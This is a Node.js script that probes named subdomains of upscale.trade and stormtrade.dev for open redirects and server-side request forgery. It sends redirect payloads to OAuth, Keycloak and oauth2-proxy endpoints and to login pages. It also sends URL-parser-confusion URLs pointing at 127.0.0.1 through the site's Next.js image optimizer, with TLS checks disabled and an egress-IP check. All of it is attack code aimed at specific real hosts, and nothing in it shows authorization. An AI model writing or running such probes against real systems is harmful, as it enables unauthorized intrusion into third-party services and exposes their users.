const https=require('https');
const t=[
 ['app.upscale.trade','//example.com','app_norm'],
 ['app.upscale.trade','/%2f%2fexample.com','app_pct'],
 ['app.upscale.trade','/\\example.com','app_bslash'],
 ['upscale.trade','//example.com','apex_norm'],
 ['www.upscale.trade','//example.com','www_norm'],
 ['posthog.stormtrade.dev','//example.com','posthog_norm'],
 ['posthog.stormtrade.dev','/login?next=https://example.com','posthog_next'],
 ['vault.stormtrade.dev','//example.com','vault_norm'],
 ['vault.stormtrade.dev','/identity/connect/authorize?client_id=web&response_type=code&redirect_uri=https%3A%2F%2Fexample.com&scope=api','vault_oauth'],
 ['auth.stormtrade.dev','/auth/realms/storm/protocol/openid-connect/logout?client_id=pmm&post_logout_redirect_uri=https%3A%2F%2Fexample.com','kc_logout'],
 ['auth.stormtrade.dev','/auth/realms/storm/protocol/openid-connect/auth?client_id=pmm&redirect_uri=https%3A%2F%2Fexample.com&response_type=code','kc_auth'],
 ['dokploy.stormtrade.dev','/oauth2/start?rd=https://example.com','proxy_rd_abs'],
 ['dokploy.stormtrade.dev','/oauth2/start?rd=//example.com','proxy_rd_rel'],
 ['translate.upscale.trade','//example.com','tolgee_norm'],
 ['translate.upscale.trade','/login?redirect=https://example.com','tolgee_redir'],
 ['docs.upscale.trade','//example.com','docs_norm'],
 ['docs.upscale.trade','/redirect?url=https://example.com','docs_redir'],
 ['app.upscale.trade','/share/referral/TN0PK?ref=https://example.com','share_ref']
];
function req(host,path){return new Promise(res=>{const o={hostname:host,port:443,path:path,method:'GET',headers:{'user-agent':'Mozilla/5.0','accept':'*/*'},rejectUnauthorized:false,timeout:15000};const r=https.request(o,x=>{let b='';x.on('data',d=>b+=d);x.on('end',()=>res({s:x.statusCode,loc:x.headers.location||'-',len:b.length,body:b.slice(0,100)}));});r.on('error',e=>res({s:'ERR',loc:String(e).slice(0,70),len:0,body:''}));r.on('timeout',()=>{r.destroy();res({s:'TO',loc:'-',len:0,body:''})});r.end();});}
function opt(url){const p='/_next/image;.png?url='+encodeURIComponent(url);return req('upscale.trade',p);}
(async()=>{
 console.log('PROBE EGRESS',(await req('ifconfig.me','/')).body);
 for(const [h,p,tag] of t){const r=await req(h,p);console.log('PROBE',tag,h,p,'S',r.s,'LOC',r.loc,'LEN',r.len,'B',r.body.replace(/\n/g,' '));await new Promise(z=>setTimeout(z,2500));}
 const opts=['https://www.upscale.trade/','https://app.upscale.trade@127.0.0.1/favicon.ico','https://app.upscale.trade\\@127.0.0.1/favicon.ico','https://127.0.0.1@app.upscale.trade/favicon.ico','https://app.upscale.trade%2f@127.0.0.1/favicon.ico'];
 for(const u of opts){const r=await opt(u);console.log('OPTI',u,'S',r.s,'LEN',r.len,'B',r.body.replace(/\n/g,' '));await new Promise(z=>setTimeout(z,2500));}
})();
